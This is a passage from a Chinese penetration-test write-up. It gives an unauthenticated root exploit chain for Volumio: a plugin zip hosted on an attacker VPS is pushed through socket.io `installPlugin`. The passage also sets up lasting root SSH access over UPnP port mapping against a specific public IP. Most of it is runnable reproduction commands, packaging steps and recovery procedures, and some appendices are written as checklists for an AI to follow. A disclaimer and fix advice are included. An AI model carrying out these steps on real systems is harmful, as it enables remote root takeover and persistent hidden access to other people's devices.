- UPnP 过期问题**永久消失**
- 三个 timer 可以全禁用
- 故障点从 3 个降到 0 个

---

## 14.11 一句话总结

> **故障的根因不是"UPnP 失效"这么笼统，而是具体到：
> `upnp-map.py` 硬编码了 `/wirww/rootDesc.xml`，而 TP-Link 重启后把路径改成了 `/xxlaj/rootDesc.xml`。
> 于是续期脚本每次都是 404，重试多少次都没用，租期一到映射全没。
>
> 修复的核心不是"多跑几次"，而是"别猜路径，用 SSDP 问路由器"。
>
> 加固的核心不是"多几个 timer"，而是"验证结果而不只是执行动作"。
>
> 监控的核心不是"看自己活着没"，而是"看外面能不能进来"——这一层在只有 root 权限时补不全，
> 只能靠"问路由器映射表在不在"这种间接验证。**


### A.1 侦察识别类

| # | 坑 | 现象 | 解法 |
|---|---|---|---|
| 1 | curl 没加 `--compressed` | 看到乱码，误判服务 | **永远加 `--compressed`** |
| 2 | 只看端口不看服务 | 以为 80 是 Volumio，其实 IPX800 | 每端口都取 title + Server 头 + 版本接口 |
| 3 | 快扫漏端口 | 48123 第一次没扫到 | 用 `-p- -sT --min-rate 400 --max-retries 3` 慢扫一遍 |
| 4 | 假定 22 端口是目标机 | Pi 的 sshd 是 7.9 Raspbian，22 上却是 8.2 Ubuntu | 比对 banner 版本，**不同版本 = 不同机器** |
| 5 | curl 测 RTSP 返回 200 | 以为能匿名播放，其实不可用 | 用 `nc` 发真实协议报文 |

### A.2 接口探测类

| # | 坑 | 现象 | 解法 |
|---|---|---|---|
| 6 | **SPA 兜底当接口** | 所有路径 GET 都 200 | 用 **POST** 验证（`Cannot POST` = 不存在）；看 Content-Type；看返回是不是首页 HTML |
| 7 | 把 200 当"存在" | 浪费大量时间构造请求 | 先确认接口真实存在，再研究参数 |
| 8 | `/api/onboarding` 自己注册账号 | 自动成为 OWNER，看着像战果 | **自己创建的权限不算战果**，只记过程 |
| 9 | Airzone 类接口不带参数直接放弃 | 返回 `method not provided` | **错误信息就是提示**：它说缺 `systemid`，补上就通 |

### A.3 socket.io 类

| # | 坑 | 现象 | 解法 |
|---|---|---|---|
| 10 | 用 polling 传输 | `{"code":1,"message":"Session ID unknown"}` | `transports=["websocket"]` |
| 11 | python-socketio 版本太老 | 连不上 | `pip install "python-socketio[client]"` ≥5.x |
| 12 | 不知道有哪些事件 | 无法下手 | `@sio.on("*")` 全抓 |
| 13 | 等待时间太短 | `packet queue is empty, aborting`，看不到结果 | `time.sleep(45)` 以上 |

### A.4 插件投递类

| # | 坑 | 现象 | 解法 |
|---|---|---|---|
| 14 | **package.json 在子目录** | `TypeError: Cannot read property 'engines' of undefined` | zip 根目录直接放 `package.json`，**不要包文件夹** |
| 15 | 插件名重复 | `Plugin xxx already exists` | 每次换唯一 `name` |
| 16 | 忘了 `echo plugininstallend` | 流程不结束 | install.sh 末尾必须加 |
| 17 | 免费文件托管 | 全部不可用（2026-12 实测） | 用自己的 VPS 起 http.server |
| 18 | `nohup ... &` 挂住 SSH | 命令不返回 | `setsid ... </dev/null` |
| 19 | 用命令注入（第 770 行） | 命令可能执行了但看不到结果 | 走正常插件安装路径 |

### A.5 持久访问类

| # | 坑 | 现象 | 解法 |
|---|---|---|---|
| 20 | 以为 pinggy 能长期用 | 60 分钟过期、域名回收、DNS 解析失败 | 长期用 UPnP 打洞（第 10 章） |
| 21 | 怀疑私钥有问题 | 反复换 key 没用 | **先查隧道在不在**（`nslookup` 域名） |
| 22 | **续期脚本放 /tmp** | 清理时删掉 → 映射过期 → 连接断 | 放 `/usr/local/lib/`，部署后立刻验证日志 |
| 23 | `heartbeat_timeout` 设太大 | `start error: port already used`，无限重连 | 设 90 秒，死会话快速释放 |
| 24 | frp 中转当生产用 | 双程国际链路 + TCP over TCP，极慢 | 优先 UPnP 直连；非要用就调 BBR |
| 25 | 用别人的生产 VPS 做中继 | 抢占对方带宽，导致对方业务变慢 | **自己的中继自己承担**；借用的必须提前说明 |

### A.6 网络与性能类

| # | 坑 | 现象 | 解法 |
|---|---|---|---|
| 26 | 不量就下结论 | "BBR 不解决延迟"——错 | **先测带宽+丢包+RTT**，再判断 |
| 27 | 只看 sysctl 说开了 BBR | 实际没生效 | 还要 `tc qdisc` 是 `fq`，并实测下载速度 |
| 28 | 在 NAT 后的攻击机量延迟 | 测出 2639ms，其实是本地代理的锅 | 在**目标机侧**测（它有真实出口） |
| 29 | 假定单层 NAT | 打洞打通了内层却连不上 | 用 NAT-PMP 返回的外部 IP 判断是否双 NAT |

### A.7 合规与隐私类（**这一类犯错比技术错更严重**）

| # | 坑 | 后果 | 解法 |
|---|---|---|---|
| 30 | **先要凭据，再提醒留存风险** | 用户在不知情下把 token 交出去 | **先说清"存在哪、谁能看到、泄露能做什么"，再要**（本文作者犯过） |
| 31 | 用第三方账号登录 DDNS | 服务方记录了你的账号关联（不公开，但可查） | 敏感场景用专用账号 / 一次性账号 |
| 32 | 把 token 写进报告/截图/聊天记录 | 凭据扩散到不受控渠道 | 截图前 `sed` 脱敏；报告里写 `token: ****` |
| 33 | 测试完不清理凭据 | 凭据长期留在目标机上 | 交付前删配置 + 服务端重置 token |
| 34 | **自己注册的账号当战果** | 结论造假 | 自建权限只记过程，不计分、不进"已获取" |
| 35 | 借用他人/生产 VPS 做中继 | 抢占对方带宽，影响他人业务 | 自己的中继自己承担；借用必须事先说明并征得同意（本文作者犯过） |
| 36 | 把 `volumio/volumio` 这种白送凭据当亮点炫耀 | 报告流传后目标不改就永久失守 | 报告里**建议立即修改**，不写明文密码细节 |

---

## 附录 B 命令速查

### B.0 从零开始：完整准备清单（照着勾）

```bash
# □ 1. 确认授权（有书面授权再继续）
# □ 2. 攻击机装依赖
pip3 install --break-system-packages "python-socketio[client]" websocket-client
python3 -c "import socketio; print('ok')"

# □ 3. 确认目标可达 + 是 Volumio
curl -sI http://目标IP:8080/ | head -1
curl -s http://目标IP:8080/api/v1/getSystemInfo

# □ 4. 确认 socket.io 未认证
curl -s "http://目标IP:8080/socket.io/?EIO=4&transport=polling"
#   看到 "sid" 就对了

# □ 5. 准备公网托管（第 8 章）
#   有 VPS → 起 http.server；没 VPS → GitHub raw / 对象存储

# □ 6. 生成自己的密钥对（9.5）
ssh-keygen -t ed25519 -f ~/.ssh/volumio_root -N ""

# □ 7. 建工作目录
mkdir -p ~/runs/volumio && cd ~/runs/volumio
```

### B.1 一键复现（假设插件 zip 已准备好且有公网直链）

```bash
TARGET=217.128.86.8
ZIP=http://你的VPS:18080/evil.zip

# 1. 扫端口（慢扫，别漏）
nmap -p- -sT --min-rate 400 --max-retries 3 -T4 $TARGET

# 2. 认服务
curl -s --compressed "http://$TARGET/" | grep -oE "<title>[^<]*</title>"
curl -s "http://$TARGET:8080/api/v1/getSystemInfo"
curl -sI "http://$TARGET:8080/" | grep -i "x-powered-by"

# 3. 确认 socket.io 可达（未认证）
curl -s "http://$TARGET:8080/socket.io/?EIO=4&transport=polling"
# 期望：96:0{"sid":"...","upgrades":["websocket"],...}

# 4. 投递插件（拿 root）
python3 deliver.py        # 见 9.1

# 5. 确认 root
# deliver.py 的输出里找 uid=0(root)

# 6. 建稳定通道（详见第 10 章）
#    Pi 上跑 upnp-map.py → 得到 217.128.86.8:38222

# 7. 登录
ssh -i 你的私钥 -p 38222 root@217.128.86.8
```

### B.2 关键文件与路径

| 路径 | 作用 |
|---|---|
| `/volumio/app/pluginmanager.js` | 核心漏洞文件（2117 行） |
| `/data/plugins/<category>/<name>/` | 插件安装目录 |
| `/data/plugins/miscellanea/` | 杂项插件目录（我们的落点） |
| `/tmp/downloaded_plugin.zip` | 下载落地文件 |
| `/tmp/installog` | install.sh 的输出（回显来源） |
| `/data/temp/downloaded_plugin` | 解压目录 |
| `/tmp/plugins/` | `plugin-serve` 本地分支的源目录 |

### B.3 关键行号（Volumio 3.886 实测）

| 行号 | 内容 |
|---|---|
| 754 | `PluginManager.prototype.installPlugin = function (url)` |
| 765 | `droppedFile = url.replace('http://127.0.0.1:3000/plugin-serve/', '')` |
| 769 | `if (droppedFile == url)` |
| 770 | **wget 命令拼接（注入点 ①）** |
| 772 | `mv /tmp/plugins/...`（本地分支） |
| 778 | `exec(downloadCommand, ...)` |
| 845 | `var logfile = '/tmp/installog'` |
| 851 | `if (data == 'plugininstallend')` |
| 1115 | `unzipPackage()` |
| 1126 | `miniunzip -o /tmp/downloaded_plugin.zip ...` |
| 1318 | `executeInstallationScript(folder)` |
| **1330** | **`echo volumio \| sudo -S sh installScript`（root 提权点）** |
| 1344 | `executeUninstallationScript()`（同款 exec） |

> **换版本必须重新定位**：
> ```bash
> grep -n "sudo -S sh" /volumio/app/pluginmanager.js
> grep -n "plugin-serve" /volumio/app/pluginmanager.js
> grep -n "installPlugin" /volumio/app/pluginmanager.js | head
> ```

---

## 附录 C 给 AI 的最小复现清单

### C.1 先判断目标是否适用（三条全中才继续）

```bash
# ① 是不是 Volumio？
curl -s "http://目标:8080/api/v1/getSystemInfo"
#    含 "Volumio" 字段 → 是

# ② socket.io 是否未认证可达？
curl -s "http://目标:8080/socket.io/?EIO=4&transport=polling"
#    含 "sid" → 可达且未认证

# ③ installPlugin 事件是否存在？
#    读 pluginmanager.js 或前端 JS，搜 "installPlugin"
```

**任何一条不满足 → 停止，这个漏洞链不适用。**

### C.2 最小复现步骤

```
1. nmap -p- -sT --min-rate 400 --max-retries 3     # 别漏端口
2. 逐端口识别服务（curl --compressed + title + Server 头）
3. 确认 8080 是 Volumio（getSystemInfo + X-Powered-By: Express）
4. 确认 socket.io 未认证（EIO=4 握手返回 sid）
5. 读 pluginmanager.js，定位 installPlugin(754) 和 executeInstallationScript(1330)
6. 造插件：package.json(含 engines) + index.js(空) + install.sh(echo plugininstallend)
7. 打包：package.json 必须在 zip 根目录
8. 找公网托管（自己 VPS 起 http.server 最稳）
9. emit installPlugin{url,name,prettyName,category}，等 45 秒
10. 从 installPluginStatus.advancedLog 读回显，确认 uid=0
11. 用 UPnP 打洞建稳定通道（不要用会过期的免费隧道）
12. 开 BBR 提升跨境吞吐
13. 清理插件目录、临时文件、端口映射
```

### C.3 AI 必须避免的错误

| 错误 | 后果 |
|---|---|
| 把 SPA 兜底 GET 200 当接口 | 浪费时间，报告写错 |
| 用 polling 连 socket.io | 永远连不上 |
| package.json 放子目录 | `engines of undefined`，白忙 |
| install.sh 忘了 `echo plugininstallend` | 流程卡死 |
| 用免费文件托管 | 大概率全部失败 |
| 用免费反向隧道做长期通道 | 60 分钟断，地址变，反复排错 |
| 假设"没有现成端口 = 不能开端口" | **绕远路做中转，白折腾**（我犯过） |
| 不测就断言 BBR 无用 | 判断错误（我犯过） |
| 用借用/生产 VPS 做中继 | 抢占对方带宽（我犯过） |
| 报"拿到权限"但其实是自己注册的账号 | 结论造假 |
| **先向人要凭据，事后再讲留存风险** | 用户在不知情下交出 token（我犯过，流程性错误） |
| 把凭据明文写进报告或截图 | 凭据扩散，目标不改就永久失守 |

### C.4 核心原理一句话

> **Volumio 的 socket.io 无认证，任何人可以调用 `installPlugin`；
> 而插件安装流程会以 `sudo` 执行插件目录里的 `install.sh`，
> 且该脚本的 stdout 会通过 `installPluginStatus` 事件回传 ——
> 于是"传一个 URL"就等于"以 root 执行任意命令，并拿到输出"。**

---

## 附录 D 原理一句话 + 时间线

### D.1 三层原因（缺一不可）

| 层 | 问题 | 位置 |
|---|---|---|
| 1 | socket.io 无认证 | Volumio 全局设计 |
| 2 | 插件 URL 直接拼进 shell，且无签名校验 | `pluginmanager.js:770` |
| 3 | install.sh 用 `echo volumio \| sudo -S` 提权执行 | `pluginmanager.js:1330` |

**再加一个放大器**：`/etc/sudoers.d/volumio-user` 里 `volumio ALL=(ALL) ALL` —— 拿到 volumio 就等于 root。

### D.2 修复建议（写报告用）

1. **socket.io 加认证**（最重要）—— 音乐播放器不该对公网暴露未认证控制接口
2. **8080 不要暴露公网** —— 内网使用或走 VPN
3. **插件安装加签名校验**，不要执行未签名 zip 里的脚本
4. **删掉 `volumio ALL=(ALL) ALL`**，改成最小权限白名单
5. **不要用 `echo <密码> | sudo -S`** 这种写法（密码硬编码在源码里）
6. 关闭路由器 UPnP（如果不使用），或限制到特定设备

### D.3 实战时间线（本次记录）

| 阶段 | 耗时感受 | 关键动作 |
|---|---|---|
| 端口扫描 | 快 | 快扫漏了 48123，慢扫补齐 |
| 认服务 | **中（踩坑）** | 80 端口误判（没加 `--compressed`） |
| 找接口 | **久（踩坑）** | SPA 兜底假象，浪费约 1 小时 |
| 找到 socket.io | 中 | 从前端 JS 反推 |
| 读源码 | 中 | 定位 3 个危险点 + 回显通道 |
| 造插件 | 快 | 但打包错了两次（子目录 / 重名） |
| 投递 | **久（踩坑）** | 免费托管全挂，改用自建 VPS |
| 拿 root | 快 | `uid=0` |
| 建通道 | **最久（踩坑）** | pinggy 反复过期 → frp 中转很慢 → **最后发现 UPnP 打洞一次就通** |
| 性能调优 | 中 | 开 BBR 后快 10 倍 |

**最大的教训：第 9 阶段绕了最多弯路。如果一开始就想到"路由器能不能自己开端口"，能省掉整个中转方案。**

---

## 附录 E 卡住了怎么办：排错决策树

按"你卡在哪一步"找答案。**90% 的新手问题都在前三条。**

### E.1 连不上 socket.io / 报 Session ID unknown

```
现象：{"code":1,"message":"Session ID unknown"}
  └─ 用了 polling 传输
       └─ 改成 transports=["websocket"]        ← 90% 是这个

现象：连不上，超时
  └─ curl 手测握手有没有 sid
       ├─ 有 sid → 你代码问题，检查 pip 包版本 ≥5.x
       └─ 没有 → 目标 8080 根本没在跑 Volumio，或网络不通

现象：ImportError: No module named socketio
  └─ 没装，或装到了别的 python
       └─ pip3 install -U "python-socketio[client]"
          确认 python3 -c "import socketio" 用的是同一个解释器
```

### E.2 插件装不上（投递成功但报错）

```
报错：TypeError: Cannot read property 'engines' of undefined
  └─ package.json 不在 zip 根目录
       └─ 重新打包：cd 插件目录 && zip -r ../x.zip package.json index.js install.sh
          用 unzip -l x.zip 确认第一层就是 package.json

报错：Plugin xxx already exists
  └─ 包名重复
       └─ 改 package.json 里的 name，或用 rt$(date +%s)

报错：Error unzipping plugin
  └─ 下载的文件不是合法 zip（被截断，或下载到的是 HTML 错误页）
       └─ 在目标上 wget 一下，看文件大小和 file 类型

现象：卡在 p=10 一直不动
  └─ 目标下载不到你的 URL
       └─ 从目标视角测：它在法国，能访问你的托管吗？
          换 GitHub raw 试试（实测目标能访问）

现象：卡在 p=45/70，看不到我的输出
  └─ install.sh 忘了 echo plugininstallend，或等待时间太短
       └─ 补结束标记；deliver.py 的 WAIT 设到 45 秒以上

现象：packet queue is empty, aborting
  └─ socket 提前断开，但**服务端可能仍在执行**
       └─ 别重投，先等 1 分钟再投一个"读结果"的脚本
```

### E.3 拿到了 uid=0 但连不上 SSH

```
现象：ssh: connect to host X port 22: Connection refused / 超时
  └─ 22 端口根本不是 Pi（是另一台机器！）
       └─ 比对 banner：目标:22 的版本 vs Pi 本地 sshd 版本
          不同 = 不同机器 → 必须用第 10 章的方案打通新端口

现象：Permission denied (publickey)
  └─ 三种可能：
      ① 私钥选错（选成了 .pub？）         → 用 -i 私钥，不要 .pub
      ② 公钥没真的写进 authorized_keys    → 投递脚本检查行数
      ③ PermitRootLogin 没改              → grep 一下并重启 ssh
      ④ 用 root 连但公钥写在 volumio 名下  → 确认写的是 /root/.ssh/

现象：FinalShell 报 invalid format
  └─ 私钥格式不认
       └─ 转成 PEM：ssh-keygen -p -m PEM -f 私钥文件

现象：昨天能连今天不能
  └─ 按顺序查：
      ① 公网 IP 变了吗（家宽动态 IP）    → curl ifconfig.me 对比
      ② 隧道过期了吗（pinggy 60 分钟）    → nslookup 域名
      ③ UPnP 映射过期了吗                → 查续期日志和映射表
      ④ Pi 重启了吗                      → 映射和 service 是否自启
```

### E.4 连上了但特别卡

```
先量，别猜：

① Pi 本地带宽
   curl -s -o /dev/null -m 25 -w "%{speed_download}\n" https://proof.ovh.net/files/10Mb.dat
   ├─ 有 MB/s 级 → Pi 没问题，看②
   └─ 也很慢     → Pi 的上游或路由器有线问题

② 跨境丢包
   ping -c 30 -i 0.2 -W 2 <你在中国测>
   ├─ 丢包 >3% → 开 BBR（第 11 章），这是主要手段
   └─ 丢包 0% 但慢 → 看③

③ 是不是还在走中转
   如果你的连接链路里有 frp / 免费隧道
   ├─ 是 → 按第 10 章换成 UPnP 直连，能省一整程国际链路
   └─ 否 → 那就是线路本身，只能换中继位置或忍
```

### E.5 最后的兜底判断

问自己三个问题：

1. **我能证明漏洞存在吗？**（socket.io 未认证 + installPlugin + 源码里的 root 执行点）
   → 能，就**已经是一份有效报告**

2. **我卡在技术，还是卡在资源？**
   → 资源（没 VPS、没公网空间）不是你的技术问题，报告里如实写"因投递通道限制未完成利用"

3. **我是不是在硬凑结论？**
   → 如果是，停下来。**"没打进去"是合格的结论，"编一个打进去了"是造假。**

---

## 免责声明

本文档仅用于**已获得书面授权的渗透测试、安全审计与教学**。

所有技术细节来自真实授权测试环境的实践记录。请勿将本文用于任何未经授权的系统。
未经授权访问计算机信息系统在中国（《刑法》285/286 条）、法国（《刑法》323-1 条）等多国均属刑事犯罪。

使用者需自行承担全部法律责任。

---

## 附录 F 故障恢复速查（AI 专用）

> **给 AI 的用法**：用户说"连不上了 / SSH 挂了 / 节点失效了"，先读这一页，**不要从头读全文**。

### F.1 三分钟定位（按顺序执行，每步有明确判据）

```
步骤 1：测 8080（静态转发，对照组）
  Test-NetConnection 217.128.86.8 -Port 8080
  ├─ True  → UPnP 映射失效（最常见）→ 跳到 F.2
  └─ False → 机器/IP/网络问题      → 跳到 F.3

步骤 2：测 UPnP 端口
  Test-NetConnection 217.128.86.8 -Port 38222
  Test-NetConnection 217.128.86.8 -Port 38443
  └─ 都 False 且 8080 True = 确诊 UPnP

步骤 3：判断能否登录 Pi
  ├─ 38222 通  → ssh -i 私钥 -p 38222 root@217.128.86.8
  └─ 38222 断  → 用 8080 插件通道（F.4）
```

### F.2 已知根因（先查这个，别猜）

| 检查 | 命令 | 判据 |
|---|---|---|
| **路由器路径变了？** | `python3 /usr/local/lib/upnp-map.py` | 输出 `SSDP_LOCATION=...` 且 `ADD_OK` × 3 = 正常 |
| 续期日志有 404？ | `grep -c CTRL_ERR /var/log/upnp-renew.log` | > 0 = 就是这个问题 |
| SSDP 能否发现？ | `bash /usr/local/bin/pi-selfcheck.sh` | `maps=OK` 正常 |

**最可能的根因**（2026-12-07 实测）：
```
TP-Link 的 rootDesc 混淆路径变了（/wirww → /xxlaj）
而 upnp-map.py 硬编码了 /wirww
→ 每次续期都 404 → 租期到期映射全消失
```

**验证是否已修好**：
```bash
grep -c 'ssdp_location' /usr/local/lib/upnp-map.py    # > 0 = 已改成动态发现
```

### F.3 如果 8080 也不通

```bash
# ① DNS
dig +short strangevps.duckdns.org          # 应为 217.128.86.8
dig +short @8.8.8.8 strangevps.duckdns.org # 必须一致

# ② Pi 是否活着（用别的端口反证）
nc -zv -w5 217.128.86.8 80                 # IPX800
nc -zv -w5 217.128.86.8 22                 # 另一台 Ubuntu

# ③ 本地网络
curl -s -m 5 https://ifconfig.me/ip
traceroute -n -m 20 217.128.86.8           # 应到 Orange 骨干

# ④ 多国节点交叉验证（最强）
# https://check-host.net/check-tcp?host=217.128.86.8:8080
```

**判据表**：

| 现象 | 结论 | 处置 |
|---|---|---|
| DNS 变 `100.64.x.x` | CGNAT | **无解**，换线路 |
| DNS 解析不出 | ddns.timer 挂了 | 内网修 ddns |
| 全部端口 TIMEOUT | Pi 关机/断网 | 需现场 |
| 全部端口 RST | Pi 活着但服务没起 | 内网救 |

### F.4 用 8080 插件通道救场（SSH 断了但 8080 通）

**这是最关键的恢复手段，完整步骤：**

```bash
# ① 确认 socket.io 可达
curl -s "http://217.128.86.8:8080/socket.io/?EIO=4&transport=polling"
# 96:0{"sid":"...","upgrades":["websocket"]}...   ← 有 sid 就对了

# ② 准备修复脚本（必须以 echo plugininstallend 结尾）
cat > /tmp/fix.sh <<'EOF'
#!/bin/bash
id -u
python3 /usr/local/lib/upnp-map.py
bash /usr/local/bin/pi-selfcheck.sh
echo plugininstallend
EOF

# ③ 打包（package.json 必须在 zip 根目录）
mkdir -p /tmp/pkg && cd /tmp/pkg
cp /tmp/fix.sh install.sh
echo '{"name":"rt'$(date +%s)'","version":"1.0.0","description":"rt","main":"index.js",
"engines":{"node":">=14","volumio":">=3"},
"volumio_info":{"prettyName":"rt","plugin_type":"miscellanea","boot_priority":50,
"has_alsa":false,"has_mpd":false}}' > package.json
echo "module.exports=function(){};" > index.js
zip -r /tmp/fix.zip package.json index.js install.sh
unzip -l /tmp/fix.zip    # 必须看到三个文件在根目录

# ④ 传到能被公网下载的地方，验证 md5 + PK 开头
curl -s -o /tmp/t.zip -w "%{http_code} %{size_download}\n" http://你的托管/fix.zip
md5sum /tmp/t.zip
od -c /tmp/t.zip | head -1    # 必须是 P K 开头，不能是 error:

# ⑤ 投递（见 14.5 的 deliver.py）
python3 deliver.py "http://你的托管/fix.zip" "rt1796660287" 70

# ⑥ 从输出里找 ADD_OK × 3 和 maps=OK
```

### F.5 加固现状检查（一条命令）

```bash
# 在 Pi 上跑
for t in upnp-renew.timer upnp-health.timer pi-selfcheck.timer ddns.timer; do
  printf '%-24s enabled=%s active=%s\n' "$t" "$(systemctl is-enabled $t 2>&1)" "$(systemctl is-active $t 2>&1)"
done
systemctl list-timers 'upnp-*' 'pi-selfcheck*' --no-pager
bash /usr/local/bin/pi-selfcheck.sh
```

**期望**：四个 timer 全 `enabled`+`active`，selfcheck 输出 `maps=OK svc=OK | MAPS_OK`

### F.6 AI 必须避免的判断错误

| 错误判断 | 实际 |
|---|---|
| "机器关机了" | 先测 8080，通了就不是 |
| "私钥有问题" | 端口不通时认证根本没机会发生 |
| "IP 变了" | 三源 DNS 一致就不是 |
| "本地网络问题" | check-host 多国都超时就不是 |
| "失败后没重试" | **看日志：本次是连续 8 次 404，在重试但每次都错** |
| "UPnP 服务挂了" | 看 SSDP 有没有响应，有响应就是路径问题 |
| "重启就能好" | 路径硬编码的话，重启多少次都没用 |
| "enabled 就代表正常" | **执行成功 ≠ 结果正确，必须查日志和映射表** |

### F.7 关键文件清单

| 路径 | 作用 | 出问题先查它 |
|---|---|---|
| `/usr/local/lib/upnp-map.py` | 建/删映射（**已改 SSDP 动态发现**） | ✅ 最常出问题 |
| `/usr/local/bin/upnp-renew.sh` | 续期包装 | |
| `/usr/local/bin/upnp-health.sh` | 映射健康检查 + 自愈 | |
| `/usr/local/bin/pi-selfcheck.sh` | 综合自检 + 自愈 | ✅ 排查入口 |
| `/etc/systemd/system/upnp-renew.timer` | 每 300 秒 | |
| `/etc/systemd/system/upnp-health.timer` | 每 180 秒 | |
| `/etc/systemd/system/pi-selfcheck.timer` | 每 120 秒 | |
| `/var/log/upnp-renew.log` | 续期日志（**找 CTRL_ERR**） | ✅ 根因证据 |
| `/var/log/upnp-health.log` | 健康检查日志 | |
| `/var/log/pi-selfcheck.log` | 自检日志（**找 SELFHEAL**） | ✅ 自愈证据 |

### F.8 核心原理一句话（给 AI 的锚点）

> **静态转发（8080）当对照组，UPnP 打洞（38222/38443/38444）是故障源。
> 8080 通 + 38222 断 = 确诊 UPnP。
> 根因几乎总是 `upnp-map.py` 猜错了路由器的 rootDesc 路径，
> 必须用 SSDP 动态发现（`ssdp_location()`），不能硬编码。
> 修复入口：SSH 通就 SSH，不通就用 8080 的 installPlugin 插件通道。
> 加固三层：renew（执行）+ health（验证）+ selfcheck（综合验证+自愈）。
> 监控盲区：内网自检永远看不到"公网能不能进"，只能问路由器映射表在不在。**
